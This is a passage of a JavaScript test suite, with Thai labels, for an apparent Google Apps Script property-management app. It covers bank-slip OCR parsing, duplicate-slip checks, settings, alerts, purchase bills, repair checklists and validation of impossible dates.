  const slip = t => ocrGuess_(ocrLines_(t.join('\n')), 'finance');
  const kp = slip(['โอนเงินสำเร็จ', '18 ต.ค. 67 14:32 น.', 'นาย สมชาย ใจดี', 'ธ.กสิกรไทย', 'xxx-x-x1234-x',
    'นาย มานะ รักงาน', 'ธ.ไทยพาณิชย์', 'xxx-x-x5678-x', 'เลขที่รายการ:', '015292143251ATF07188',
    'จำนวน:', '1,500.00 บาท', 'ค่าธรรมเนียม:', '0.00 บาท']);
  check('สลิป K PLUS: ยอดเงินอยู่บรรทัดถัดจาก "จำนวน:"', kp.amount, 1500);
  check('สลิป K PLUS: วันที่ พ.ศ. 2 หลัก', kp.date, '2024-10-18');
  check('สลิป K PLUS: เวลา', kp.time, '14:32');
  check('สลิป K PLUS: เลขที่รายการอยู่บรรทัดถัดไป', kp.ref, '015292143251ATF07188');
  check('สลิป K PLUS: รู้ว่าเป็นสลิป + ธนาคาร', [kp.isSlip, kp.bank], [true, 'กสิกรไทย']);
  check('สลิปไม่ถูกแยกเป็นรายการสินค้า', kp.items.length, 0);
  check('ฟอร์มรายรับ-รายจ่ายได้ช่องตรง', [kp.fields.date, kp.fields.amount], ['2024-10-18', 1500]);

  const scb = slip(['SCB', 'ทำรายการสำเร็จ', '01 พ.ย. 2569 - 09:15', 'รหัสอ้างอิง: 202611011234567890', 'จาก',
    'นาย สมชาย ใจดี', 'xxx-xxx123-4', 'ไปยัง', 'การไฟฟ้าส่วนภูมิภาค', 'จำนวนเงิน', '2,345.50', 'ยอดเงินคงเหลือ 15,000.00']);
  check('สลิป SCB: ไม่เอายอดคงเหลือในบัญชีเป็นยอดโอน', scb.amount, 2345.5);
  check('สลิป SCB: ผู้รับเงิน', scb.vendor, 'การไฟฟ้าส่วนภูมิภาค');
  check('สลิป SCB: เดาหมวดค่าไฟฟ้าได้', scb.kind, 'ค่าไฟฟ้า');
  check('สลิป SCB: วันที่ + เวลา', [scb.date, scb.time], ['2026-11-01', '09:15']);

  const en = slip(['Transfer successful', 'Krungthai', '18 Oct 2026, 08:05', 'To: SOMSRI JAIDEE',
    'Amount 980.00 THB', 'Fee 10.00 THB', 'Transaction ID 2026101812345678']);
  check('สลิปภาษาอังกฤษ: ยอด/วันที่/ผู้รับ/อ้างอิง', [en.amount, en.date, en.vendor, en.ref, en.bank],
    [980, '2026-10-18', 'SOMSRI JAIDEE', '2026101812345678', 'กรุงไทย']);
  check('ปีในบรรทัดวันที่ไม่ถูกเดาเป็นยอดเงิน',
    slip(['ใบเสร็จรับเงิน', '5 ม.ค. 2569', 'ค่าแรงช่าง 850.00']).amount, 850);

  // ---- สลิปซ้ำ ----
  const fin = api('finance.save', { _key: admKey, record: { date: '2026-10-18', kind: 'ค่าไฟฟ้า', amount: 1500,
    note: 'สลิปกสิกรไทย · เวลา 14:32 น. · อ้างอิง 015292143251ATF07188' } });
  check('บันทึกรายการพร้อมเลขอ้างอิงสลิป', fin.ok, true);
  let dup = api('slip.check', { _key: admKey, refs: ['015292143251ATF07188'] });
  check('สแกนสลิปเดิมซ้ำ → เจอรายการเดิม', [dup.ok, dup.data.length, dup.data[0] && dup.data[0].label], [true, 1, 'รายรับ-รายจ่าย']);
  check('แก้รายการเดิม ไม่นับตัวเองเป็นสลิปซ้ำ',
    api('slip.check', { _key: admKey, refs: ['015292143251ATF07188'], exceptId: fin.data.id }).data.length, 0);
  check('เลขอ้างอิงสั้นเกินไม่เช็ค (กันชนมั่ว)', api('slip.check', { _key: admKey, refs: ['1500'] }).data.length, 0);
  {
    const realUser = global.Session.getActiveUser;
    global.Session.getActiveUser = () => ({ getEmail: () => '' });   // คนนอก ไม่ใช่เจ้าของชีต
    check('ยังไม่ล็อกอินเช็คสลิปไม่ได้', api('slip.check', { refs: ['015292143251ATF07188'] }).ok, false);
    global.Session.getActiveUser = realUser;
  }
  check('ค้นหาทั้งระบบเจอรายการรายรับ-รายจ่ายด้วย',
    api('app.search', { _key: admKey, q: '015292143251ATF07188' }).data.some(h => h.module === 'finance'), true);
  api('finance.delete', { _key: admKey, id: fin.data.id });

  // ---- แนบรูปแล้วกรอกให้เลย ----
  check('ค่าตั้งต้นของระบบใหม่: แนบรูปแล้วกรอกให้เลย', DEFAULT_SETTINGS.filter(d => d.key === 'ocr_autofill')[0].value, 'เติมให้เลย');
  setSetting_('ocr_autofill', 'ถามก่อนเติม');   // ค่าตั้งต้นรุ่นเก่าที่ซ่อนการอ่านไว้หลังปุ่ม
  check('ค่ารุ่นเก่า "ถามก่อนเติม" ถือเป็นกรอกให้เลย', api('app.bootstrap', { _key: admKey }).data.settings.ocrAutofill, 'เติมให้เลย');
  const ocrItem = () => api('settings.list', { _key: admKey }).data.groups
    .reduce((a, g) => a.concat(g.items), []).filter(i => i.key === 'ocr_autofill')[0];
  check('หน้าตั้งค่าแสดงค่าใหม่ ไม่ใช่ค่าที่ไม่มีในตัวเลือก', ocrItem().value, 'เติมให้เลย');
  check('เลือก "ให้กดเติมเอง" ได้', api('settings.save', { _key: admKey, values: { ocr_autofill: 'ให้กดเติมเอง' } }).ok, true);
  check('bootstrap ส่ง "ให้กดเติมเอง"', api('app.bootstrap', { _key: admKey }).data.settings.ocrAutofill, 'ให้กดเติมเอง');
  check('ค่า "ถามก่อนเติม" เลือกใหม่ไม่ได้แล้ว', api('settings.save', { _key: admKey, values: { ocr_autofill: 'ถามก่อนเติม' } }).ok, false);
  api('settings.save', { _key: admKey, values: { ocr_autofill: 'เติมให้เลย' } });

  setSetting_('ocr_enabled', 'ปิด');
  check('ปิดสวิตช์แล้วเรียกไม่ได้',
    api('ocr.read', { _key: admKey, dataUrl:'data:image/jpeg;base64,QUJD' }).ok, false);
  setSetting_('ocr_enabled', 'เปิด');
}

console.log('\n── 19. รอบตรวจข้อมูลใหม่ ──');
{
  const admKey = getSetting_('admin_token', '');

  check('ค่าตั้งต้นคือ 5 นาที ไม่ใช่ 25 วินาที', getSetting_('refresh_seconds', ''), '300');
  check('bootstrap ส่งรอบตรวจไปให้หน้าเว็บ',
    api('app.bootstrap', { _key: admKey }).data.settings.refreshSeconds, 300);

  // หน้าตั้งค่าต้องเป็นตัวเลือกที่อ่านรู้เรื่อง ไม่ใช่ช่องกรอกวินาที
  const item = api('settings.list', { _key: admKey }).data.groups
    .reduce((a, g) => a.concat(g.items), []).filter(i => i.key === 'refresh_seconds')[0];
  check('เป็นตัวเลือก ไม่ใช่ช่องกรอกตัวเลข', item.type, 'select');
  check('ตัวเลือกเก็บเป็นวินาที แต่โชว์เป็นนาที',
    item.options.filter(o => o.value === '300')[0].label.indexOf('5 นาที') >= 0, true);
  check('มีตัวเลือกปิดการตรวจอัตโนมัติ', item.options.filter(o => o.value === '0').length, 1);
  check('ค่าที่เลือกอยู่ตรงกับที่บันทึกไว้', item.value, '300');

  check('เลือก 15 นาทีได้', api('settings.save', { _key: admKey, values: { refresh_seconds: '900' } }).ok, true);
  check('บันทึกเป็นวินาทีลงชีตจริง', getSetting_('refresh_seconds', ''), '900');
  check('ค่านอกตัวเลือกถูกปฏิเสธ',
    api('settings.save', { _key: admKey, values: { refresh_seconds: '7' } }).ok, false);
  check('ค่านอกตัวเลือกไม่ถูกเขียนทับ', getSetting_('refresh_seconds', ''), '900');
  api('settings.save', { _key: admKey, values: { refresh_seconds: '300' } });

  // ตัวย้ายรุ่น 5: ระบบเก่าที่ตั้งไว้ 25 วินาที ต้องถูกดันเป็น 5 นาที
  setSetting_('refresh_seconds', '25');
  check('ระบบเก่า 25 วินาที ถูกดันเป็น 5 นาที',
    (migrateV5RefreshRate_(), getSetting_('refresh_seconds', '')), '300');
  setSetting_('refresh_seconds', '0');
  check('ใครตั้งปิดไว้เอง ต้องไม่ไปยุ่ง',
    (migrateV5RefreshRate_(), getSetting_('refresh_seconds', '')), '0');
  setSetting_('refresh_seconds', '1800');
  check('ใครตั้งห่างไว้เอง ต้องไม่ไปยุ่ง',
    (migrateV5RefreshRate_(), getSetting_('refresh_seconds', '')), '1800');
  setSetting_('refresh_seconds', '300');

  // รุ่นข้อมูลต้องขยับจริงเมื่อบันทึก ไม่งั้นหน้าเว็บจะไม่รู้ว่าต้องโหลดใหม่
  const v1 = api('app.version', { _key: admKey }).data.version;
  const added = api('purchase.save',
    { _key: admKey, record: { item: 'ทดสอบรุ่นข้อมูล', price: 1, buyDate: '2026-01-01' } });
  const v2 = api('app.version', { _key: admKey }).data.version;
  check('บันทึกแล้วรุ่นข้อมูลเปลี่ยน (หน้าเว็บถึงจะรู้ว่าต้องโหลดใหม่)', v1 !== v2, true);
  api('purchase.delete', { _key: admKey, id: added.data.id });
}

console.log('\n── 20. บิลเดียวหลายรายการ (ซื้อออนไลน์) ──');
{
  const admKey = getSetting_('admin_token', '');

  // --- แยกบรรทัด ---
  const L = parseLines_('ปั๊มน้ำ 750W | 1 | เครื่อง | 4250\nสายไฟ VAF 2x1.5 | 20 | เมตร | 17.5');
  check('แยกได้ 2 รายการ', L.length, 2);
  check('ชื่อสินค้าครบ ไม่โดนตัด', L[0].name, 'ปั๊มน้ำ 750W');
  check('จำนวนกับหน่วยแยกกันถูก', [L[1].qty, L[1].unit], [20, 'เมตร']);
  check('คิดราคารวมต่อรายการให้', L[1].total, 350);
  check('ชื่อที่มี x ไม่ถูกตีความเป็นคูณ', L[1].name, 'สายไฟ VAF 2x1.5');

  check('เขียนกลับเป็นข้อความรูปแบบเดิมได้', formatLines_(L),
    'ปั๊มน้ำ 750W | 1 | เครื่อง | 4250\nสายไฟ VAF 2x1.5 | 20 | เมตร | 17.5');
  check('อ่าน-เขียนวนกลับแล้วได้เท่าเดิม', parseLines_(formatLines_(L)), L);

  // --- รูปแบบที่กรอกไม่ครบ ต้องไม่พัง ---
  check('3 ช่อง = ชื่อ|จำนวน|ราคา', parseLines_('เทปพันสายไฟ | 3 | 15')[0].total, 45);
  check('2 ช่อง = ชื่อ|ราคา (ถือว่า 1 ชิ้น)', parseLines_('ค่าส่ง | 50')[0].total, 50);
  check('ช่องเดียว = ชื่ออย่างเดียว', parseLines_('ของแถม')[0].total, 0);
  check('บรรทัดว่างถูกข้าม', parseLines_('ก | 1 | ชิ้น | 10\n\n   \nข | 2 | ชิ้น | 5').length, 2);
  check('ตัวเลขเพี้ยนไม่ทำให้ยอดเป็น NaN', parseLines_('ของ | มั่ว | ชิ้น | เท่าไหร่ก็ไม่รู้')[0].total, 0);
  check('ช่องว่างเปล่าได้ array ว่าง', parseLines_(''), []);
  check('| ในชื่อสินค้าไม่ทำโครงสร้างพัง',
    parseLines_(formatLines_([{name:'ท่อ PVC | 4 หุน', qty:2, unit:'เส้น', unitPrice:35}]))[0].name, 'ท่อ PVC / 4 หุน');

  // --- ยอดรวมของบิล ---
  const bill = billOf_({ lines: 'ก | 2 | ชิ้น | 100\nข | 1 | ชิ้น | 250', shipping: 40, discount: 90 });
  check('ค่าสินค้ารวมถูก', bill.itemsTotal, 450);
  check('ยอดรวมทั้งบิล = ค่าสินค้า + ค่าส่ง − ส่วนลด', bill.grand, 400);
  check('นับจำนวนรายการในบิลได้', bill.count, 2);
  check('บิลที่ไม่มีรายการย่อย ยอดเป็น 0 ไม่ใช่ NaN', billOf_({}).grand, 0);
  check('ทศนิยมไม่เพี้ยน (0.1+0.2)', billOf_({ lines: 'ก | 3 | ชิ้น | 0.1' }).grand, 0.3);

  // --- บันทึกจริงผ่าน api ---
  const r = api('purchase.save', { _key: admKey, record: {
    item: '', buyDate: '2026-03-15', vendor: 'Shopee ร้าน ABC', orderNo: '2603ABCXYZ',
    lines: 'ปั๊มน้ำ 750W | 1 | เครื่อง | 4250\nสายไฟ VAF | 20 | เมตร | 17.5\nเทปพันสายไฟ | 3 | ม้วน | 15',
    shipping: 60, discount: 100
  }});
  check('บันทึกบิลหลายรายการได้', r.ok, true);
  const saved = findRow_(SHEETS.PURCHASES, r.data.id);
  // 4250 + (20×17.5=350) + (3×15=45) = 4645 · +60 ค่าส่ง −100 ส่วนลด = 4605
  check('ราคารวมถูกคิดให้อัตโนมัติ', saved.price, 4605);
  check('จำนวนรวมนับจากทุกรายการ', saved.qty, 24);
  check('เว้นชื่อบิลว่างไว้ ระบบตั้งให้เอง', saved.item, 'ปั๊มน้ำ 750W และอีก 2 รายการ');
  check('หน่วยตั้งให้เป็น "รายการ"', saved.unit, 'รายการ');
  check('เลขที่คำสั่งซื้อถูกเก็บ', saved.orderNo, '2603ABCXYZ');

  // ต้องเข้าไปรวมในยอดค่าใช้จ่ายตามปกติ
  const inList = api('purchase.list', { _key: admKey, year: '2026' }).data
    .filter(x => x.id === r.data.id)[0];
  check('รายการโผล่ในตารางพร้อมรายการย่อย', inList.bill.count, 3);
  check('หน้าเว็บได้ยอดแยกค่าส่ง/ส่วนลดไปแสดง',
    [inList.bill.shipping, inList.bill.discount], [60, 100]);

  // ค้นหาต้องเจอจากชื่อสินค้าที่อยู่ในบิลย่อย
  check('ค้นหาเจอจากชื่อสินค้าในบิลย่อย',
    api('app.search', { _key: admKey, q: 'เทปพันสายไฟ' }).data.some(x => x.title.indexOf('ปั๊มน้ำ') >= 0), true);

  // แก้ไขแล้วยอดต้องคิดใหม่
  api('purchase.save', { _key: admKey, record: Object.assign({}, saved, {
    lines: 'ปั๊มน้ำ 750W | 1 | เครื่อง | 4250', shipping: 0, discount: 0
  })});
  check('แก้รายการย่อยแล้วยอดรวมคิดใหม่', findRow_(SHEETS.PURCHASES, r.data.id).price, 4250);

  // ของเดิมที่ไม่มีรายการย่อย ต้องไม่ถูกแตะ
  const plain = api('purchase.save', { _key: admKey, record: {
    item: 'ซื้อชิ้นเดียวแบบเดิม', buyDate: '2026-03-16', qty: 2, unit: 'ชิ้น', price: 999
  }});
  const p2 = findRow_(SHEETS.PURCHASES, plain.data.id);
  check('รายการแบบเดิมยังกรอกราคาเองได้', p2.price, 999);
  check('รายการแบบเดิมจำนวนไม่ถูกเขียนทับ', p2.qty, 2);
  check('รายการแบบเดิมชื่อไม่ถูกเขียนทับ', p2.item, 'ซื้อชิ้นเดียวแบบเดิม');

  api('purchase.delete', { _key: admKey, id: r.data.id });
  api('purchase.delete', { _key: admKey, id: plain.data.id });
  check('ลบแล้วจำนวนรายการกลับเท่าเดิม', readRows_(SHEETS.PURCHASES).length, 94);
}

console.log('\n── 21. ศูนย์แจ้งเตือน ──');
{
  const admKey = getSetting_('admin_token', '');
  const r = api('app.alerts', { _key: admKey });
  check('เรียกศูนย์แจ้งเตือนได้', r.ok, true);

  const a = r.data;
  check('มีตัวเลขงานค้างของทุกโมดูลที่ต้องมี',
    ['repairs', 'ac', 'building', 'purchases'].every(k => typeof a.counts[k] === 'number'), true);
  check('ตัวเลขไม่ติดลบ', Object.keys(a.counts).every(k => a.counts[k] >= 0), true);
  check('รวมจำนวนเรื่องที่ต้องดูได้', typeof a.total === 'number' && a.total >= 0, true);
  check('มีเวลาที่คำนวณล่าสุด', typeof a.at === 'string' && a.at.length > 0, true);

  // ตัวเลขต้องตรงกับข้อมูลจริง ไม่ใช่ตัวเลขลอย ๆ
  const openNow = listRoomRepairs_('all', 'all', 'all')
    .filter(x => x.status !== 'เสร็จสิ้น' && x.status !== 'ยกเลิก').length;
  check('งานซ่อมค้างตรงกับข้อมูลจริง', a.counts.repairs, openNow);
  check('ล้างแอร์ = ห้องที่ถึงกำหนดล้างในตารางล้างแอร์',
    a.counts.ac, acMatrix_(String(new Date().getFullYear())).overdue.length);
  // ตัวเลขบนเมนู = จำนวนรายการในกล่องแจ้งเตือนของหน้านั้นพอดี (เดิมนับคนละแบบ เมนูบอก 4 แต่กล่องว่าง)
  check('ตัวเลขบนเมนูตรงกับจำนวนรายการในกล่องทุกหน้า',
    Object.keys(a.counts).every(k => a.counts[k] === a.items.filter(x => x.module === k).length), true);
  check('งานซ่อมที่ยังไม่เสร็จทุกงานอยู่ในกล่อง (ไม่ใช่แค่ที่เลยกำหนด)',
    a.items.filter(x => x.module === 'repairs').length, openNow);
  check('ทุกการแจ้งเตือนมีรหัสคงที่ไว้จำว่าเห็นแล้ว', a.items.every(x => !!x.key), true);
  check('รหัสไม่ซ้ำกัน', new Set(a.items.map(x => x.key)).size, a.items.length);

  // แจ้งเตือนแต่ละรายการต้องมีข้อมูลพอให้หน้าเว็บพาไปถูกที่
  if (a.items.length) {
    check('ทุกการแจ้งเตือนบอกได้ว่าอยู่โมดูลไหน', a.items.every(x => !!x.module), true);
    check('ทุกการแจ้งเตือนมีหัวข้อ', a.items.every(x => !!x.title), true);
    check('ทุกการแจ้งเตือนมีระดับความสำคัญ',
      a.items.every(x => ['danger', 'warn', 'info'].indexOf(x.level) >= 0), true);
    check('เรียงเรื่องด่วนไว้บนสุด',
      a.items.filter(x => x.level === 'danger').length === 0 || a.items[0].level === 'danger', true);
  }

  // เพิ่มงานซ่อมค้างหนึ่งงาน ตัวเลขต้องขยับตาม (นี่คือหัวใจของ "อัปเดตสด")
  const before = api('app.alerts', { _key: admKey }).data.counts.repairs;
  const added = api('repair.save', { _key: admKey, record: {
    room: '311', items: 'ทดสอบงานค้าง', status: 'รอดำเนินการ', reportDate: '2026-01-05'
  }});
  check('เพิ่มงานซ่อมได้', added.ok, true);
  check('ตัวเลขงานค้างเพิ่มขึ้นทันที',
    api('app.alerts', { _key: admKey }).data.counts.repairs, before + 1);

  // ปิดงานแล้วตัวเลขต้องลดลง
  api('repair.save', { _key: admKey, record: Object.assign(
    findRow_(SHEETS.ROOM_REPAIRS, added.data.id), { status: 'เสร็จสิ้น' }) });
  check('ปิดงานแล้วตัวเลขลดลง',
    api('app.alerts', { _key: admKey }).data.counts.repairs, before);

  api('repair.delete', { _key: admKey, id: added.data.id });
  check('ลบแล้วกลับมาเท่าเดิม', api('app.alerts', { _key: admKey }).data.counts.repairs, before);

  // คนที่เปิดดูอย่างเดียวก็ต้องเห็นการแจ้งเตือนได้ (เป็นแค่การอ่าน)
  setSetting_('share_link_enabled', 'เปิด');
  check('ผู้ที่เปิดดูอย่างเดียวดูการแจ้งเตือนได้',
    api('app.alerts', { _key: getSetting_('view_token', '') }).ok, true);
  setSetting_('share_link_enabled', 'ปิด');

  // ต้องปลอมเป็นคนนอกก่อน ไม่งั้นทางลัด "เจ้าของชีตเข้าได้เสมอ" จะให้ผ่าน
  const realOwner = global.Session.getActiveUser;
  global.Session.getActiveUser = () => ({ getEmail: () => '' });
  check('ยังไม่ล็อกอิน ดูการแจ้งเตือนไม่ได้', api('app.alerts', {}).ok, false);
  global.Session.getActiveUser = realOwner;
}

console.log('\n── 22. เช็คลิสต์งานซ่อม ──');
{
  const admKey = getSetting_('admin_token', '');

  // --- อ่านเช็คลิสต์ ---
  const t = parseTodo_('[x] ยาแนวห้องน้ำ | ระบบน้ำ/สุขภัณฑ์\n[ ] เก็บสีห้อง | สี/ผนัง/ฝ้า');
  check('แยกได้ 2 งาน', t.length, 2);
  check('อ่านสถานะติ๊กถูก', [t[0].done, t[1].done], [true, false]);
  check('แยกชื่องานกับประเภทงานออกจากกัน', [t[0].name, t[0].category], ['ยาแนวห้องน้ำ', 'ระบบน้ำ/สุขภัณฑ์']);
  check('เขียนกลับได้รูปแบบเดิม', formatTodo_(t),
    '[x] ยาแนวห้องน้ำ | ระบบน้ำ/สุขภัณฑ์\n[ ] เก็บสีห้อง | สี/ผนัง/ฝ้า');
  check('อ่าน-เขียนวนกลับได้เท่าเดิม', parseTodo_(formatTodo_(t)), t);

  // --- ของเดิมต้องอ่านได้ ไม่ต้องพิมพ์ใหม่ ---
  const old = parseTodo_('1.ยาแนว 2.เก็บสีห้อง 3.เก็บสีเฟอร์นิเจอร์');
  check('ข้อความเดิมแบบ "1.x 2.y" แตกเป็นรายการได้', old.length, 3);
  check('ตัดเลขลำดับออกให้', old.map(x => x.name), ['ยาแนว', 'เก็บสีห้อง', 'เก็บสีเฟอร์นิเจอร์']);
  check('ของเดิมยังไม่ติ๊ก', old.every(x => x.done === false), true);
  check('แบบหลายบรรทัดเปล่า ๆ ก็อ่านได้', parseTodo_('ทาสี\nล้างแอร์').length, 2);
  check('ช่องว่างได้ array ว่าง', parseTodo_(''), []);
  check('| ในชื่องานไม่ทำโครงสร้างพัง',
    parseTodo_(formatTodo_([{done:false, name:'เปลี่ยนท่อ | 4 หุน', category:'ระบบน้ำ/สุขภัณฑ์'}]))[0].name,
    'เปลี่ยนท่อ / 4 หุน');

  // --- ความคืบหน้า ---
  check('นับความคืบหน้าถูก', todoStats_(t), { total: 2, done: 1, pending: 1, percent: 50 });
  check('ไม่มีงานเลย ไม่หารด้วยศูนย์', todoStats_([]).percent, 0);

  // --- สถานะเดินหน้าตามเช็คลิสต์ แต่ไม่ถอยหลัง ---
  check('ติ๊กครบ → เสร็จสิ้น', statusFromTodo_('กำลังซ่อม', { total:3, done:3, pending:0 }), 'เสร็จสิ้น');
  check('ติ๊กบางส่วน → กำลังซ่อม', statusFromTodo_('รอดำเนินการ', { total:3, done:1, pending:2 }), 'กำลังซ่อม');
  check('ยังไม่ติ๊กเลย → คงสถานะเดิม', statusFromTodo_('นัดหมายแล้ว', { total:3, done:0, pending:3 }), 'นัดหมายแล้ว');
  check('ยกเลิกแล้วไม่ถูกเปลี่ยน', statusFromTodo_('ยกเลิก', { total:2, done:2, pending:0 }), 'ยกเลิก');
  check('ติ๊กออกจากใบที่ปิดแล้ว → กลับมากำลังซ่อม',
    statusFromTodo_('เสร็จสิ้น', { total:3, done:2, pending:1 }, true), 'กำลังซ่อม');
  check('กดบันทึกเอง ระบบไม่ดึงสถานะที่ผู้ใช้เลือกไว้ถอยหลัง',
    statusFromTodo_('เสร็จสิ้น', { total:3, done:0, pending:3 }), 'เสร็จสิ้น');

  // --- บันทึกจริงผ่าน api ---
  const r = api('repair.save', { _key: admKey, record: {
    room: '311', reportDate: '2026-02-10',
    items: 'ยาแนวห้องน้ำ | ระบบน้ำ/สุขภัณฑ์\nเก็บสีห้อง | สี/ผนัง/ฝ้า\nเปลี่ยนก๊อกน้ำ | ระบบน้ำ/สุขภัณฑ์'
  }});
  check('บันทึกงานซ่อมหลายจุดได้', r.ok, true);
  let saved = findRow_(SHEETS.ROOM_REPAIRS, r.data.id);
  check('เก็บเป็นเช็คลิสต์รูปแบบมาตรฐาน', saved.items.split('\n').length, 3);
  check('ทุกบรรทัดมีช่องติ๊ก', saved.items.split('\n').every(l => l.indexOf('[') === 0), true);
  check('ประเภทงานของทั้งใบ ใช้ตัวที่พบบ่อยสุด', saved.category, 'ระบบน้ำ/สุขภัณฑ์');
  check('ยังไม่ติ๊กอะไร สถานะยังเป็นรอดำเนินการ', saved.status, 'รอดำเนินการ');

  // --- ติ๊กทีละงานจากหน้ารายการ ---
  const t1 = api('repair.toggle', { _key: admKey, id: r.data.id, index: 0, done: true });
  check('ติ๊กงานแรกได้', t1.ok, true);
  check('ติ๊กแล้วความคืบหน้าขยับ', t1.data.progress.done, 1);
  check('ติ๊กบางส่วนแล้วสถานะเป็นกำลังซ่อม', findRow_(SHEETS.ROOM_REPAIRS, r.data.id).status, 'กำลังซ่อม');

  api('repair.toggle', { _key: admKey, id: r.data.id, index: 1, done: true });
  const t3 = api('repair.toggle', { _key: admKey, id: r.data.id, index: 2, done: true });
  check('ติ๊กครบทุกงานแล้วสถานะเป็นเสร็จสิ้นเอง',
    findRow_(SHEETS.ROOM_REPAIRS, r.data.id).status, 'เสร็จสิ้น');
  check('ความคืบหน้าเต็ม 100%', t3.data.progress.percent, 100);

  // ติ๊กกลับ ต้องกลับมาเป็นกำลังซ่อม
  api('repair.toggle', { _key: admKey, id: r.data.id, index: 1, done: false });
  check('ติ๊กออกแล้วกลับมากำลังซ่อม', findRow_(SHEETS.ROOM_REPAIRS, r.data.id).status, 'กำลังซ่อม');

  check('ติ๊กรายการที่ไม่มีอยู่ ถูกปฏิเสธ',
    api('repair.toggle', { _key: admKey, id: r.data.id, index: 99, done: true }).ok, false);
  check('ติ๊กงานที่ไม่มีอยู่ ถูกปฏิเสธ',
    api('repair.toggle', { _key: admKey, id: 'ไม่มีจริง', index: 0, done: true }).ok, false);

  // --- หน้าเว็บต้องได้เช็คลิสต์ที่แตกแล้ว ---
  const inList = api('repair.list', { _key: admKey, year: 'all', room: 'all', status: 'all' })
    .data.filter(x => x.id === r.data.id)[0];
  check('ส่งเช็คลิสต์ไปให้หน้าเว็บ', inList.todo.length, 3);
  check('ส่งความคืบหน้าไปด้วย', inList.progress.done, 2);
  check('แต่ละงานมีประเภทของตัวเอง', inList.todo[0].category, 'ระบบน้ำ/สุขภัณฑ์');

  // --- ภาพรวมรายห้องต้องได้เช็คลิสต์เหมือนกัน (หน้าซ่อมแซมตามห้องอ่านจากตรงนี้) ---
  const mx = api('repair.matrix', { _key: admKey, year: 'all' }).data;
  const inMx = [].concat.apply([], mx.rooms.map(x => x.records)).filter(x => x.id === r.data.id)[0];
  check('ภาพรวมรายห้องส่งเช็คลิสต์ไปด้วย', inMx.todo.length, 3);
  check('ภาพรวมรายห้องส่งความคืบหน้าไปด้วย', inMx.progress.done, 2);
  check('นับจุดที่ยังค้างของทั้งปีได้', typeof mx.openTasks, 'number');
  check('ห้องนั้นนับจุดที่ยังค้างได้',
    mx.rooms.filter(x => x.room === '311')[0].openTasks, 1);

  // --- คนที่ดูอย่างเดียวติ๊กไม่ได้ ---
  setSetting_('share_link_enabled', 'เปิด');
  check('คนที่เปิดดูอย่างเดียวติ๊กไม่ได้',
    api('repair.toggle', { _key: getSetting_('view_token', ''), id: r.data.id, index: 0, done: false }).ok, false);
  setSetting_('share_link_enabled', 'ปิด');

  api('repair.delete', { _key: admKey, id: r.data.id });
  check('ลบแล้วจำนวนงานกลับเท่าเดิม', readRows_(SHEETS.ROOM_REPAIRS).length, 42);
}

console.log('\n── 23. ห้องที่ยังไม่ได้ลงทะเบียน ──');
{
  const admKey = getSetting_('admin_token', '');
  // เพิ่มห้องใหม่ ปรับเลขห้อง หรือพิมพ์เลขห้องผิด — ของเดิมจะยังนับในยอดรวม
  // แต่หายไปจากช่องห้อง ทำให้ตัวเลขไม่ลงกันและกดเข้าไปดูงานนั้นไม่ได้
  const r = api('repair.save', { _key: admKey,
    record: { room: '999', items: '[ ] ทดสอบห้องนอกทะเบียน', bookDate: '2026-01-01', cost: 1500 } });
  check('บันทึกงานซ่อมของห้องนอกทะเบียนได้', r.ok, true);

  const m = repairMatrix_('all');
  check('ห้องนอกทะเบียนโผล่ในภาพรวมงานซ่อม', m.rooms.some(x => x.room === '999'), true);
  check('ผลรวมช่องห้องเท่ากับยอดรวมทั้งปี',
    m.rooms.reduce((a, x) => a + x.count, 0), m.totalJobs);

  const a = api('ac.save', { _key: admKey,
    record: { room: '998', bookDate: '2026-02-01', serviceDate: '2026-02-01', cost: 600 } });
  check('ห้องนอกทะเบียนโผล่ในตารางล้างแอร์', acMatrix_('all').rooms.some(x => x.room === '998'), true);

  const cp = api('report.costPerRoom', { _key: admKey, year: 'all' }).data;
  const row = cp.rooms.filter(x => x.room === '999')[0];
  check('ค่าใช้จ่ายของห้องนอกทะเบียนไม่หายจากรายงาน', row ? row.total : 'ไม่มีแถวห้อง 999', 1500);

  api('repair.delete', { _key: admKey, id: r.data.id });
  api('ac.delete', { _key: admKey, id: a.data.id });
  check('ลบข้อมูลแล้วห้องนั้นหายไปด้วย', repairMatrix_('all').rooms.some(x => x.room === '999'), false);
  check('ห้องในทะเบียนยังอยู่ครบ 24 ห้อง', repairMatrix_('all').rooms.length, 24);
}

console.log('\n── 24. วันที่ที่ไม่มีอยู่จริง ──');
{
  // new Date(2026,1,31) ไม่ error แต่เลื่อนไปเป็น 3 มี.ค. เงียบ ๆ
  // ในสมุดบัญชีคือยอดไปโผล่ผิดเดือนโดยไม่มีใครรู้
  check('31 ก.พ. แบบ ISO ถูกปฏิเสธ', toIsoDate_('2026-02-31'), '');
  check('31/02 แบบไทยถูกปฏิเสธ', toIsoDate_('31/02/2569'), '');
  check('29 ก.พ. ปีที่ไม่ใช่อธิกสุรทิน ถูกปฏิเสธ', toIsoDate_('29/02/2569'), '');
  check('29 ก.พ. ปีอธิกสุรทิน ผ่าน', toIsoDate_('29/02/2567'), '2024-02-29');
  check('31 ธ.ค. ผ่าน', toIsoDate_('2026-12-31'), '2026-12-31');
  check('วันสุดท้ายของเดือน 30 วัน ผ่าน', toIsoDate_('30/04/2569'), '2026-04-30');
  check('31 เม.ย. ถูกปฏิเสธ', toIsoDate_('31/04/2569'), '');
}

console.log('\n── 25. วันที่ที่กรอกมาแล้วอ่านไม่ออก ──');
{
  const admKey = getSetting_('admin_token', '');
  // เดิมบันทึกผ่านโดยเก็บวันที่เป็นค่าว่าง แถวนั้นจึงถูกนับในยอดรวมของปี
  // (ปีถูกเดาจากค่าสำรอง) แต่ไม่โผล่ในเดือนไหนเลย ยอดสรุปกับกราฟจึงไม่ตรงกัน
  const before = financeSummary_('2026');
  const r = api('finance.save', { _key: admKey,
    record: { date: '31/02/2569', kind: 'ค่าไฟฟ้า', amount: 9999 } });
  check('วันที่ที่ไม่มีอยู่จริง ถูกปฏิเสธตั้งแต่ตอนบันทึก', r.ok, false);
  check('บอกให้รู้ว่าผิดตรงไหน', /ไม่มีวันนี้อยู่จริง/.test(r.error || ''), true);
  check('ยอดรวมไม่ขยับ', Math.round(financeSummary_('2026').expense), Math.round(before.expense));

  check('วันที่ซื้อที่อ่านไม่ออก ถูกปฏิเสธ',
    api('purchase.save', { _key: admKey, record: { item: 'ทดสอบ', price: 1, buyDate: '31/04/2569' } }).ok, false);
  check('วันที่ชำระที่อ่านไม่ออก ถูกปฏิเสธ',
    api('debt.savePayment', { _key: admKey,
      record: { ledger: 'หนี้หลัก', payDate: '2026-02-30', principal: 100 } }).ok, false);

